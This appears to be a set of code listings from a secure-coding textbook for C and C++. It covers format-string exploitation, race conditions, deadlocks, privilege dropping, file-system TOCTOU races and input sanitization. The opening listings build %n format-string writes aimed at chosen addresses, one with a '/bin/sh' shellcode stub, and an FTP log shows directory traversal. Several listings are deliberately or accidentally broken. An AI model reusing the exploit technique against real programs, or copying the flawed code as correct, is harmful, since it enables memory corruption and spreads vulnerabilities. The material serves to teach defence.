2 printf ("%10u%n", 1, &i); /* i = 10 */
3 printf ("%100%n", 1, &i); /* i = 100 */

1 printf("%16u%n%16u%n%32u%n%44u\n",
2 1, (int *) &foo[0], 1, (int *) &foo[1],
3 1, (int *) &foo[2], 1, (int *) &foo[3]);

01 unsigned int already_written, width_field;
02 unsigned int write_byte;
03 char buffer[256];
04
05 already_written = 506;
06
07 // first byte
08 write_byte = 0x3C8;
09 already_written %= 0x100;
10
11 width_field = (write_byte - already_written) % 0x100;
12 if (width_field < 10) width_field += 0x100;
13 sprintf(buffer, "%%%du%x%n", width_field);
14 strcat(format, buffer);
15
16 // second byte
17 write_byte = 0x3FA;
18 already_written += width_field;
19 already_written %= 0x100;
20
21 width_field = (write_byte - already_written) % 0x100;
22 if (width_field < 10) width_field += 0x100;
23 sprintf(buffer, "%%%du%x%n", width_field);
24 strcat(format, buffer);
25
26 // third byte
27 write_byte = 0x442;
28 already_written += width_field;
29 already_written %= 0x100;
30

31 width_field = (write_byte - already_written) % 0x100;
32 if (width_field < 10) width_field += 0x100;
33 sprintf(buffer, "%%%du%x%n", width_field);
34 strcat(format, buffer);
35
36 // fourth byte
37 write_byte = 0x501;
38 already_written += width_field;
39 already_written %= 0x100;
40

41 width_field = (write_byte - already_written) % 0x100;
42 if (width_field < 10) width_field += 0x100;
43 sprintf(buffer, "%%%du%x%n", width_field);
44 strcat(format, buffer);





```c
01 unsigned char exploit[1024] = "\x90\x90\x90\x90...\x90";
02 char format[1024];
03
04 strcpy(format, "\xaa\xaa\xaa\xaa");
05 strcat(format, "\xdc\xdf\xf5\x42\x01");
06 strcat(format, "\xaa\xaa\xaa\xaa");
07 strcat(format, "\xdd\xdf\xf5\x42\x01");
08 strcat(format, "\xaa\xaa\xaa\xaa");
09 strcat(format, "\xde\xdf\xf5\x42\x01");
10 strcat(format, "\xaa\xaa\xaa\xaa");
11 strcat(format, "\xdf\xf5\x42\x01");
12
13 for (i=0; i < 61; i++) {
14 strcat(format, "%x");
15 }
16
17 /* code to write address goes here */
18
19 printf(format);
```

```c
#include <stdio.h>
#include <string.h>

int main(void) {

    static unsigned char shellcode[1024] =
    "\x90\x09\x09\x09\x09\x09\x09/bin/sh";

    size_t i;
    unsigned char format_str[1024];

    strcpy(format_str, "\xaa\xaa\xaa\xaa");
    strcat(format_str, "\xb4\x9b\x04\x08");
    strcat(format_str, "\xcc\xcc\xcc\xcc");
    strcat(format_str, "\xb6\x9b\x04\x08");

    for (i=0; i < 3; i++) {
        strcat(format_str, "%x");
    }

    /* code to write address goes here */

    printf(format_str);
    exit(0);
}
```

```c
01 static unsigned int already_written, width_field;
02 static unsigned int write_word;
03 static char convert_spec[256];
04
05 already_written = 28;
06
07 // first word
08 write_word = 0x9020;
09 already_written %= 0x10000;
10
11 width_field = (write_word-already_written) % 0x10000;
12 if (width_field < 10) width_field += 0x10000;
13 snprintf(convert_spec, "%%0%du%%n", width_field);
14 strcat(format_str, convert_spec);
15
16 // last word
17 already_written += width_field;
18 write_word = 0x0804;
19 already_written %= 0x10000;
20
21 width_field = (write_word-already_written) % 0x10000;
22 if (width_field < 10) width_field += 0x10000;
23 snprintf(convert_spec, "%%0%du%%n", width_field);
24 strcat(format_str, convert_spec);
```

```c
01 int i, j, k = 0;
02
03 printf(
04 "%4$5u%3$n%5$5u%2$n%6$5u%1$n\n",
05 &k, &j, &i, 5, 6, 7
06 );
07
08 printf("i = %d, j = %d, k = %d\n", i, j, k);
09
10 Output:
11 5 6 7
12 i = 5, j = 10, k = 15
```

```c
01 static unsigned int already_written, width_field;
02 static unsigned int write_word;
03 static char convert_spec[256];
04
05 already_written = 16;
06
07 // first word
08 write_word = 0x9020;
09 already_written %= 0x10000;
10
11 width_field = (write_word-already_written) % 0x10000;
12 if (width_field < 10) width_field += 0x10000;
13 snprintf(convert_spec, "%%4s%du%%5$n", width_field);
14 strcat(format_str, convert_spec);
15
16 // last word
17 already_written += width_field;
18 write_word = 0x0804;
19 already_written %= 0x10000;
20
21 width_field = (write_word-already_written) % 0x10000;
22 if (width_field < 10) width_field += 0x10000;
23 snprintf(convert_spec, "%%6s%du%7$n", width_field);
24 strcat(format_str, convert_spec);
```

```c
#include <stdio.h>
#include <string.h>

int main(int argc, char * argv[]) {
    int x, y;
    static char format[256] = "%d * %d = ";

    x = atoi(argv[1]);
    y = atoi(argv[2]);

    if (strcmp(argv[3], "hex") == 0) {
        strcat(format, "0x%x\n");
    }
    else {
        strcat(format, "%d\n");
    }

    printf(format, x, y, x * y);

    exit(0);
}
```

```c
#define vsnprintf(buf, size, fmt, list) \
vsprintf(buf, fmt, list)
```

```c
#include <stdio.h>
int main(void) {

 char filename[256];
 FILE *f;

 char format[256];

 fscanf(stdin, "%s", filename);
 f = fopen(filename, "r"); /* read only */

 if (f == NULL) {
 sprintf(format, "Error opening file %s\n", filename);
 fprintf(stderr, format);
 exit(-1);
 }
 fclose(f);
```

```cpp
#include <iostream>
#include <fstream>
using namespace std;

int main(void) {
    string filename;
    ifstream ifs;
    cin >> filename;
    ifs.open(filename.c_str());
    if (ifs.fail()) {
        cerr << "Error opening " << filename << endl;
        exit(-1);
    }
    ifs.close();
}
```

```c
#define va_start(ap,v)
  (ap=(va_list)_ADDRESSOF(v)+_INTSIZEOF(v)); \
  int va_count = va_arg(ap, int)
#define va_arg(ap,t) \
  (*(t *)((ap+=_INTSIZEOF(t))-_INTSIZEOF(t))); \
  if (va_count-- == 0) abort();
int main(void) {
  int av = -1;
  av = average(5, 6, 7, 8, -1); // works
  av = average(5, 6, 7, 8); // fails
  return 0;
}
```

```asm
av = average(5, 6, 7, 8); // fails
- 1. push 8
- 2. push 7
- 3. push 6
- 4. push 4 // 4 var args (and 1 fixed)
- 5. push 5
- 6. call average
- 7. add esp, 14h
- 8. mov dword ptr [av], eax
```

```c
#include <unistd.h>
#include <errno.h>

int main(void) {
    execl("usage", "%s%s%s%s%s%s%s%s%s%s%s%s", NULL);
    return(-1);
}
```

```c
char *err_msg;
#define MAX_MSG_SIZE 24
void handler(int signum) {
    strcpy(err_msg, "SIGINT encountered.");
}

int main(void) {
    signal(SIGINT, handler);
    err_msg = (char *)malloc(MAX_MSG_SIZE);
    if (err_msg == NULL) {
    /* handle error condition */
    }
    strcpy(err_msg, "No errors yet.");
    /* main code loop */
    return 0;
}
```

```c
short int x = 0;

// Thread 1                 // Thread 2
x = 100;                    x = 300;
```

```c
struct {int x:8; int y:8;} s;
s.x = 0; s.y = 0;

// Thread 1                 // Thread 2
s.x = 123;                 s.y = 45;
```

```c
#include <signal.h>

sig_atomic_t interrupted; /* bug: not declared volatile */

void sigint_handler(int signum) {
    interrupted = 1; /* assignment may not be visible in main() */
}

int main(void) {
    signal(SIGINT, sigint_handler);
    while (!interrupted) { /* loop may never terminate */
    /* do something */
    }
    return 0;
}
```

```c
#include <signal.h>
volatile sig_atomic_t interrupted;
void sigint_handler(int signum) {
    interrupted = 1;
}
int main(void) {
    signal(SIGINT, sigint_handler);
    while (!interrupted) {
        /* do something */
    }
    return 0;
}
```

```c
volatile int buffer_ready;
char buffer[BUF_SIZE];

void buffer_init() {
    for (size_t i = 0; i < BUF_SIZE; i++)
        buffer[i] = 0;
    buffer_ready = 1;
}
```

```c
int x = 0, y = 0, r1 = 0, r2 = 0;

// Thread 1           // Thread 2
x = 1;                 y = 1;
r1 = y;                r2 = x;
```

```cpp
#include <thread>
#include <iostream>
using namespace std;

int shared_data = 0;

void thread_function(int id) {
    shared_data = id; // start of race window on shared_data
    cout << "Thread " << id << " set shared value to "
        << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
        << shared_data << endl;
    // end of race window on shared_data
}

int main(void) {
    const size_t thread_size = 10;
    thread threads[thread_size];

    for (size_t i = 0; i < thread_size; i++)
        threads[i] = thread(thread_function, i);

    for (size_t i = 0; i < thread_size; i++)
        threads[i].join();
    // Wait until all threads are complete before main() continues

    cout << "Done" << endl;
    return 0;
}
```

```cpp
int shared_lock = 0;

void thread_function(int id) {
    while (shared_lock) // race window on shared_lock begins here
    sleep(1);
    shared_lock = 1; // race window on shared_lock ends here
    shared_data = id; // race window on shared_data begins here
    cout << "Thread " << id << " set shared value to "
    << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
    << shared_data << endl;
    // race window on shared_data ends here
    shared_lock = 0;
}
```

```cpp
mutex shared_lock;

void thread_function(int id) {
    shared_lock.lock();
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    shared_lock.unlock();
}
```





```cpp
mutex shared_lock;

void thread_function(int id) {
    lock_guard<mutex> lg(shared_lock);
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    // lg destroyed and mutex implicitly unlocked here
}
```

```cpp
volatile atomic_flag shared_lock;

void thread_function(int id) {
    while (shared_lock.test_and_set()) sleep(1);
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    shared_lock.clear();
}
```

```cpp
atomic<int> shared_lock;

void thread_function(int id) {
    int zero = 0;
    while (!atomic_compare_exchange_weak(&shared_lock, &zero, 1))
        sleep(1);
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    usleep(id * 100);
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    shared_lock = 0;
}
```

```cpp
int x = 0, y = 0, r1 = 0, r2 = 0;

// Thread 1             // Thread 2
x = 1;                  y = 1;
r1 = y;                 r2 = x;
```

```cpp
int x = 0, y = 0, r1 = 0, r2 = 0;

// Thread 1                     // Thread 2
x = 1;                         y = 1;
atomic_thread_fence(           atomic_thread_fence(
  memory_order_seq_cst);         memory_order_seq_cst);
r1 = y;                        r2 = x;
```

```cpp
#include <pthread.h>

int increment_counter() {
    static int count = 0;
    static pthread_mutex_t mutex = PTHREAD_MUTEX_INITIALIZER;

    pthread_mutex_lock(&mutex);
    count++;
    int result = count;
    pthread_mutex_unlock(&mutex);

    return result;
}
```

```cpp
#include <iostream>
#include <thread>
#include <mutex>
using namespace std;

int shared_data = 0;
mutex *locks = NULL;
int thread_size;

void thread_function(int id) {
    if (id % 2)
        for (int i = 0; i < thread_size; i++)
            locks[i].lock();
    else
        for (int i = thread_size - 1; i >= 0; i--)
            locks[i].lock();

    shared_data = id;
    cout << "Thread " << id << " set data to " << id << endl;
    if (id % 2)
        for (int i = thread_size - 1; i >= 0; i--)
            locks[i].unlock();
    else
        for (int i = 0; i < thread_size; i++)
            locks[i].unlock();
}

int main(int argc, char** argv) {
    thread_size = atoi(argv[1]);
    thread *threads = new thread[thread_size];
    locks = new mutex[thread_size];

    for (int i = 0; i < thread_size; i++)
        threads[i] = thread(thread_function, i);

    for (int i = 0; i < thread_size; i++)
        threads[i].join();

    // Wait until threads are complete before main() continues
    delete[] locks;
    delete[] threads;

    return 0;
}
```

```cpp
void thread_function(int id) {
    for (int i = 0; i < thread_size; i++)
        locks[i].lock();

    shared_data = id;
    cout << "Thread " << id << " set data to " << id << endl;

    for (int i = thread_size - 1; i >= 0; i--)
        locks[i].unlock();
}
```

```cpp
#include <thread>
#include <iostream>
#include <mutex>

using namespace std;

int accounts[2];
mutex locks[2];

void thread_function(int id) { // id is 0 or 1
    // We transfer money from our account to the other account.
    int amount = (id + 2) * 10;
    lock_guard<mutex> this_lock(locks[id]);
    lock_guard<mutex> that_lock(locks[1 - id]);
    accounts[id] -= amount;
    accounts[1 - id] += amount;
    cout << "Thread " << id << " transferred $" << amount
         << " from account " << id << " to account " << 1 - id << endl;
}

int main(void) {
    const size_t thread_size = 2;
    thread threads[thread_size];

    for (size_t i = 0; i < 2; i++)
        accounts[i] = 100;
    for (size_t i = 0; i < 2; i++)
        cout << "Account " << i << " has $" << accounts[i] << endl;

    for (size_t i = 0; i < thread_size; i++)
        threads[i] = thread(thread_function, i);

    for (size_t i = 0; i < thread_size; i++)
        threads[i].join();
    // Wait until threads are complete before main() continues

    for (size_t i = 0; i < 2; i++)
        cout << "Account " << i << " has $" << accounts[i] << endl;
    return 0;
}
```

```cpp
void thread_function(int id) { // id is 0 or 1
    // We transfer money from our account to the other account.
    int amount = (id + 2) * 10;
    int lo_id = id;
    int hi_id = id;
    if (lo_id > hi_id) {
        int tmp = lo_id;
        lo_id = hi_id;
        hi_id = tmp;
    }
    // now lo_id < hi_id

    lock_guard<mutex> this_lock(locks[lo_id]);
    lock_guard<mutex> that_lock(locks[hi_id]);
    accounts[id] -= amount;
    accounts[!id] += amount;
    cout << "Thread " << id << " transferred $" << amount
         << " from account " << id << " to account " << !id << endl;
}
```

```cpp
void thread_function(int id) {
    shared_lock.lock();
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    // do other stuff
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    if (id != 1) shared_lock.unlock();
}
```

```cpp
#include <thread>
#include <iostream>
#include <mutex>

using namespace std;

int shared_data = 0;
mutex shared_lock;

void shared_function(int id) {
    shared_lock.lock();
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    shared_lock.unlock();
    // do other stuff
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
}

int main(void) {
    const size_t thread_size = 3;
    thread threads[thread_size];

    for (size_t i = 0; i < thread_size; i++)
        threads[i] = thread(shared_function, i);

    for (size_t i = 0; i < thread_size; i++)
        threads[i].join();
    // Wait until threads are complete before main() continues

    cout << "Done" << endl;
    return 0;
}
```

```cpp
void thread_function(int id) {
    shared_lock lock();
    shared_data = id;
    cout << "Thread " << id << " set shared value to "
         << shared_data << endl;
    // do other stuff
    cout << "Thread " << id << " has shared value as "
         << shared_data << endl;
    shared_lock.unlock();
}
```

```c
#include <glib.h>
#include <glib-object.h>

struct Node {
    void *data;
    Node *next;
};

struct Queue {
    Node *head;
    Node *tail;
};

Queue* queue_new(void) {
    Queue *q = g_slice_new(sizeof(Queue));
    q->head = q->tail = g_slice_new(sizeof(Node));
    return q;
}

void queue_enqueue(Queue *q, gpointer data) {
    Node *node;
    Node *tail;
    Node *next;
    node = g_slice_new(Node);
    node->data = data;
    node->next = NULL;
    while (TRUE) {
        tail = q->tail;
        next = tail->next;
        if (tail != q->tail) {
            continue;
        }
        if (next != NULL) {
            CAS(&q->tail, tail, next);
            continue;
        }
        if (CAS(&tail->next, NULL, node)) {
            break;
        }
    }
    CAS(&q->tail, tail, node);
}

gpointer queue_dequeue(Queue *q) {
    Node *node;
    Node *tail;
    Node *next;
    Node *head;
    gpointer data;
    while (TRUE) {
        head = q->head;
        tail = q->tail;
        next = head->next;
        if (head != q->head) {
            continue;
        }
        if (next == NULL) {
            return NULL; // Empty
        }
        if (head == tail) {
            CAS(&q->tail, tail, next);
            continue;
        }
        data = next->data;
        if (CAS(&q->head, head, next)) {
            break;
        }
    }

    g_slice_free(Node, head);
    return data;
}
```





```c
01 void queue_enqueue(Queue *q, gpointer data) {
02     Node *next;
03     Node *tail;
04     Node *next;
05     Node *node = g_slice_new(Node);
06     node->data = data;
07     node->next = NULL;
08     while (TRUE) {
09         tail = q->tail;
10         LF_HAZARD_SET(0, tail); // Mark tail as hazardous
11         if (tail == q->tail) { // Check tail hasn't changed
12             continue;
13         }
14         next = tail->next;
15         if (tail == q->tail) {
16             continue;
17         }
18         if (next == NULL) {
19             CAS(&q->tail, tail, next);
20             continue;
21         }
22         if (CAS(&tail->next, NULL, node)) {
23             break;
24         }
25     }
26     CAS(&q->tail, tail, node);
27 }
28
29 gpointer queue_dequeue(Queue *q) {
30     Node *node;
31     Node *tail;
32     Node *next;
33     while (TRUE) {
34         head = q->head;
35         LF_HAZARD_SET(0, head); // Mark head as hazardous
36         if (head == q->head) { // Check head hasn't changed
37             continue;
38         }
39         tail = q->tail;
40         next = head->next;
41         LF_HAZARD_SET(1, next); // Mark next as hazardous
42         if (head == q->head) {
43             continue;
44         }
45         if (next == NULL) {
46             return NULL; // Empty
47         }
48         if (head == tail) {
49             CAS(&q->tail, tail, next);
50             continue;
51         }
52         data = next->data;
53         if (CAS(&q->head, head, next)) {
54             break;
55         }
56     }
57     LF_HAZARD_UNSET(head); // Retire head, and perform
58     // reclamation if needed.
59     return data;
60 }
```

```c
01 volatile atomic_flag lock = ATOMIC_FLAG_INIT;
02
03 // ...
04
05 void *thread_function(void *ptr) {
06     size_t thread_num = (pthread_t*) ptr - threads; // get which
07     //index in thread array
08     while (!atomic_flag_test_and_set(&lock)) {} // spinlock
09     lock = 1;
10     shared_data = thread_num;
11     // do other stuff
12     printf("thread %u set shared value to %u\n", (int) thread_num,
13     (int) shared_data);
14     atomic_flag_clear(&lock);
15     return NULL;
16 }
```

```c
1 FILE *fopen(
2    const char * restrict filename,
3    const char * restrict mode
4 );
```

```c
int open(const char *path, int oflag, ...);
int close(int fildes);
```

```cpp
01 #include <iostream>
02 #include <fstream>
03 
04 using namespace std;
05 
06 int main(void) {
07 ifstream infile;
08 infile.open("test.txt", ifstream::in);
09 char c;
10 while (infile >> c)
11 cout << c;
12 infile.close();
13 return 0;
14 }
```

```
drwx------ 2 usr1 cert 512 Aug 20 2003 risk_management
lrwxrwxrwx 1 usr1 cert 15 Apr 7 09:11 risk_mgmt -> risk_management
-rw-r--r-- 1 usr1 cert 1754 Mar 8 18:11 words05.ps
-r-sr-xr-x 1 root bin 9176 Apr 6 2012 /usr/bin/rs
-r-sr-sr-x 1 root sys 2196 Apr 6 2012 /usr/bin/passwd
```

```c
1 fname = login_getcapstr(lc,"copyright",NULL,NULL);
2 if (fname != NULL && (f=fopen(fname,"r")) != NULL) {
3 while (fgets(buf, sizeof(buf), f) != NULL)
4 fputs(buf, stdout);
5 fclose(f);
6 }
```

```c
1 int setresuid(
2  uid_t ruid, uid_t euid, uid_t suid
3 );
```

```
$ ls -l /usr/bin/passwd
-r-sr-xr-x 1 root bin [...] /usr/bin/passwd
```

```
$ ls -l /sbin/ping
-r-sr-xr-x 1 root bin [...] /sbin/ping
```

```c
01 setlocale(LC_ALL, "");
02
03 icmp_sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
04 socket_errno = errno;
05
06 uid = getuid();
07 if (setuid(uid)) {
08 perror("ping: setuid");
09 exit(-1);
10 }
```

```
1 /* perform a restricted operation */
2 setup_secret();
3 uid_t uid = /* unprivileged user */
4 /* Drop privileges temporarily to uid */
5 if (setresuid(-1, uid, geteuid()) < 0) {
6 /* handle error */
7 }
8 /* continue with general processing */
9 some_other_loop();
```

```
01 /* perform unprivileged operation */
02 some_other_loop();
03 /* Restore dropped privileges.
04 Assumes SSUID is elevated */
05 uid_t ruid, euid, suid;
06 if (getresuid(&ruid, &euid, &suid) < 0) {
07 /* handle error */
08 }
09 if (setresuid(-1, suid, -1) < 0) {
10 /* handle error */
11 }
12 /* continue with privileged processing */
13 setup_secret();
```

```
01 /* perform a restricted operation */
02 setup_secret();
03 /
04 /* Drop privileges permanently.
05  * Assumes RUID is unprivileged
06  */
07 if (setresuid(getuid(), getuid(), getuid()) < 0) {
08   /* handle error */
09 }
10 /* continue with general processing */
11 some_other_loop();
```

```
01 /* perform a restricted operation */
02 setup_secret();
03
04 uid_t uid = /* unprivileged user */
05 gid_t gid = /* unprivileged group */
06 /* Drop privileges temporarily to uid & gid */
07 if (setresgid(-1, gid, getegid()) < 0) {
08 /* handle error */
09 }
10 if (setresuid(-1, uid, geteuid()) < 0) {
11 /* handle error */
12 }
13
14 /* continue with general processing */
15 some_other_loop();
```

```
1 if (setresuid(-1, uid, geteuid()) < 0) {
2 /* handle error */
3 }
4 if (setresgid(-1, gid, getegid()) < 0) {
5 /* will fail because EUID no longer 0! */
6 }
```

```
1 mode_t old_umask = umask(~S_IRUSR);
2 FILE *fout = fopen("fred", "w");
3 /* ... */
4 fclose(fout);
```

```
CLIENT> CONNECT server
220 FTP4ALL FTP server ready. Time is Tue Oct 01, 2002 20:59.
Name (server:username): test
331 Password required for test.
Password:
230-Welcome, test - Last logged in Tue Oct 01, 2002 20:15 !

CLIENT> pwd
257 "/" is current directory.

CLIENT> ls -l
200 PORT command successful.
150 Opening ASCII mode data connection for /bin/ls.
Total 1
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../.FAKEME5.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../.FAKEME2.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../FAKEME1.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 ...\.FAKEME4.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../FAKEME3.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 /tmp/ftptest/FAKEME6.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 C:\temp\FAKEME7.txt
-rw-r----- 0 nobody nogroup 54 Oct 01 20:10 FAKEFILE.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 misc.txt
226 Directory listing completed.

CLIENT> GET *.*
Opening ASCII data connection for FAKEFILE.txt...
Saving as "FAKEFILE.txt"

Opening ASCII data connection for .././FAKEME2.txt...
Saving as ".././FAKEME2.txt"

Opening ASCII data connection for /tmp/ftptest/FAKEME6.txt...
Saving as "/tmp/ftptest/FAKEME6.txt"
```

```c
1 const char *safepath = "/usr/lib/safefile/";
2 size_t spl = strlen(safepath);
3 if (!strncmp(fn, safepath, spl)) {
4     process_libfile(fn);
5 }
else abort();
```

```
1 fd = open("/home/rcs/.conf", O_RDWR);
2 if (fd < 0) abort();
3 write(fd, userbuf, userlen);
```

```c
1 struct stat stbl;
2 if ((lstat(fname, &stbl) == 0) && // file exists
3 (S_ISREG(stbl.st_mode)) && // regular file
4 (stbl.st_nlink <= 1) ) { // no hard links
5 fd = open(fname, O_RDONLY);
6 }
else {
/* handle error */
}
```

```c
#ifdef O_NOFOLLOW
#define OPEN_FLAGS O_NOFOLLOW | O_NONBLOCK
#else
#define OPEN_FLAGS O_NONBLOCK
#endif

/* ... */

struct stat orig_st;
struct stat open_st;
int fd;
int flags;
char *file_name;

if ((lstat(file_name, &orig_st) != 0)
    || (!S_ISREG(orig_st.st_mode))) {
    /* handle error */
}

fd = open(file_name, OPEN_FLAGS | O_WRONLY);
if (fd == -1) {
    /* handle error */
}

if (fstat(fd, &open_st) != 0) {
    /* handle error */
}

if ((orig_st.st_mode != open_st.st_mode) ||
    (orig_st.st_ino != open_st.st_ino) ||
    (orig_st.st_dev != open_st.st_dev)) {
    /* file was tampered with */
}

/* Optional: drop the O_NONBLOCK now that
 * we are sure this is a regular file
 */
if ((flags = fcntl(fd, F_GETFL)) == -1) {
    /* handle error */
}

if (fcntl(fd, F_SETFL, flags & ~O_NONBLOCK) != 0) {
    /* handle error */
}

/* operate on file */

close(fd);
```

```
01 HANDLE hFile = CreateFile(
02 pFullPathName, 0, 0, NULL, OPEN_EXISTING, 0, NULL
03 );
04 if (hFile == INVALID_HANDLE_VALUE) {
05 /* handle error */
06 }
07 else {
08 if (GetFileType(hFile) != FILE_TYPE_DISK) {
09 /* handle error */
10 }
11 /* operate on file */
12 }
```



```
1 struct stat st;
2 if (stat("good.txt", &st) == -1) {
3 /* handle error */
4 }
```

```
01 struct stat st;
02 char *file_name;
03
04 /* initialize file_name */
05
06 int fd = open(file_name, O_RDONLY);
07 if (fd == -1) {
08 /* handle error */
09 }
10
11 if ((fstat(fd, &st) == -1) ||
12 (st.st_uid != getuid()) ||
13 (st.st_gid != getgid())) {
14 /* file does not belong to user */
15 }
16
17 /*... read from file ...*/
18
19 close(fd);
20 fd = -1;
```

```
01 ...
02 chdir("");
03 chdir("/tmp/a");
04 chdir("b");
05 chdir("c");
06 // race window
07 chdir("..");
08 rmdir("c");
09 unlink("*");
10 ...
```

```
01 #include <stdio.h>
02 #include <unistd.h>
03
04 int main(void) {
05     FILE *fd;
06
07     if (access("a_file", W_OK) == 0) {
08         puts("access granted.");
09         fd = fopen("a_file", "wb+");
10         /* write to the file */
11         fclose(fd);
12     }
13     ...
14     return 0;
15 }
```

```
01 char *file_name;
02 int new_file_mode;
03
04 /* initialize file_name and new_file_mode */
05
06 int fd = open(
07     file_name, O_CREAT | O_WRONLY, new_file_mode
08 );
09 if (fd == -1) {
10     /* handle error */
11 }
```

```
01 char *file_name;
02 int new_file_mode;
03
04 /* initialize file_name and new_file_mode */
05
06 int fd = open(
07     file_name, O_CREAT | O_EXCL | O_WRONLY, new_file_mode
08 );
09 if (fd == -1) {
10     /* handle error */
11 }
```

```
1 errno_t res = fopen_s(&fp, file_name, "wx");
2 if (res != 0) {
3     /* handle error */
4 }
```

```
01 #include <iostream>
02 #include <fstream>
03
04 using namespace std;
05
06 int main(void) {
07   char *file_name = * initial value *;
08
09   ifstream fi(file_name);// attempt to open as input file
10   if (!fi) {
11     // file doesn't exist; so it's safe [sic] to
12     // create it and write to it
13     ofstream fo(file_name);
14
15     // write to file_name
16     // ...
17   }
18   else { // file exists; close and handle error
19     fi.close();
20     // handle error
21   }
```

```
01 int lock(char *fn) {
02 int fd;
03 int sleep_time = 100;
04 while (((fd=open(fn, O_WRONLY | O_EXCL |
05 O_CREAT, 0)) == -1) && errno == EEXIST) {
06 usleep(sleep_time);
07 sleep_time *= 2;
08 if (sleep_time > MAX_SLEEP)
09 sleep_time = MAX_SLEEP;
10 }
11 return fd;
12 }
13 void unlock(char *fn) {
14 if (unlink(fn) == -1) {
15 err(1,"file unlock");
16 }
17 }
```

```
01 struct stat orig_st;
02 struct stat new_st;
03 char *file_name;
04
05 /* initialize file_name */
06
07 int fd = open(file_name, O_WRONLY);
08 if (fd == -1) {
09 /* handle error */
10 }
11
12 /*... write to file ...*/
13

14 if (fstat(fd, &orig_st) == -1) {
15 /* handle error */
16 }
17 close(fd);
18 fd = -1;
19
20 /* ... */
21

22 fd = open(file_name, O_RDONLY);
23 if (fd == -1) {
24 /* handle error */
25 }
26

27 if (fstat(fd, &new_st) == -1) {
28 /* handle error */
29 }
30

31 if ((orig_st.st_dev != new_st.st_dev) ||
32 (orig_st.st_ino != new_st.st_ino)) {
33 /* file was tampered with! */
34 }
35


36
37 /*... read from file ...*/
38 close(fd);
39 fd = -1;
```

```
01 char *filename = /* file name */;
02 char *userbuf = /* user data */;
03 unsigned int userlen = /* length of userbuf string */;
04
05 struct stat lstat_info;
06 int fd;
07 /* ... */
08 if (lstat(filename, &lstat_info) == -1) {
09 /* handle error */
10 }
11
12 if (!S_ISLNK(lstat_info.st_mode)) {
13 fd = open(filename, O_RDWR);
14 if (fd == -1) {
15 /* handle error */
16 }
17 }
18 if (write(fd, userbuf, userlen) < userlen) {
19 /* handle error */
20 }
```

```
01 char *filename = /* file name */;
02 char *userbuf = /* user data */;
03 unsigned int userlen = /* length of userbuf string */;
04
05 struct stat lstat_info;
06 struct stat fstat_info;
07
08 int fd;
09 /* ... */
10 if (lstat(filename, &lstat_info) == -1) {
11 /* handle error */
12 }
13
14 fd = open(filename, O_RDWR);
15 if (fd == -1) {
16 /* handle error */
17 }
18
19 if (fstat(fd, &fstat_info) == -1) {
20 /* handle error */
21 }
22

23 if (lstat_info.st_mode == fstat_info.st_mode &&
24 lstat_info.st_ino == fstat_info.st_ino &&
25 lstat_info.st_dev == fstat_info.st_dev) {
26 if (write(fd, userbuf, userlen) < userlen) {
27 /* handle error */
28 }
```

```
1 char *file_name = /* something */;
2 char *userbuf = /* something */;
3 unsigned int userlen = /* length of userbuf string */;
4
5 int fd = open(file_name, O_RDWR | O_NOFOLLOW);
6 if (fd == -1) {
7 /* handle error */
8 }
9 write(fd, userbuf, userlen);
```

```
01 int main(int argc, char *argv[]) {
02   static char bad_chars[] = "/ ;|<>&`t";
03   char * user_data;
04   char * cp; /* cursor into example string */
05
06   user_data = getenv("QUERY_STRING");
07   for (cp = user_data; *(cp += strcspn(cp, bad_chars));)
08     *cp = '_';
09   exit(0);
10 }
```

```
01 int main(void) {
02 static char ok_chars[] = "abcdefghijklmnopqrstuvwxyz\
03 ABCDEFGHIJKLMNOPQRSTUVWXYZ\
04 1234567890_-.@";
05
06 char *user_data; /* ptr to the environment string */
07 char *cp; /* cursor into example string */
08
09 user_data = getenv("QUERY_STRING");
10 printf("%s\n", user_data);
11 for (cp = user_data; *cp += strspn(cp, ok_chars)); )
12 *cp = ' ';
13 printf("%s\n", user_data);
14 exit(0);
15 }
```

```
01 char buf[MAX];
02 int cch;
03 ManipulateString(buf, &cch);
04 buf[cch] = '\0';
```

```
01 mov eax, D[WORD PTR _ech$[ebp]]
02 mov D[WORD PTR $T1[ebp]], eax
03 cmp D[WORD PTR $T1[ebp]], 20 ; 0000014H
04 jae SHORT $LN3@main
05 jmp SHORT $LN4@main
06 $LN3@main:
07 call __report_rangecheckfailure
08 $LN4@main:
09 mov ecx, D[WORD PTR $T1[ebp]]
10 mov BYTE PTR _buf$[ebp+ecx], 0
```

```
01 char buf[MAX];
02 int cch;
03 ManipulateString(buf, &cch);
04 if (((unsigned int) cch) >= MAX) {
05     __report_rangecheckfailure();
06 }
07 buf[cch] = '\0';
```

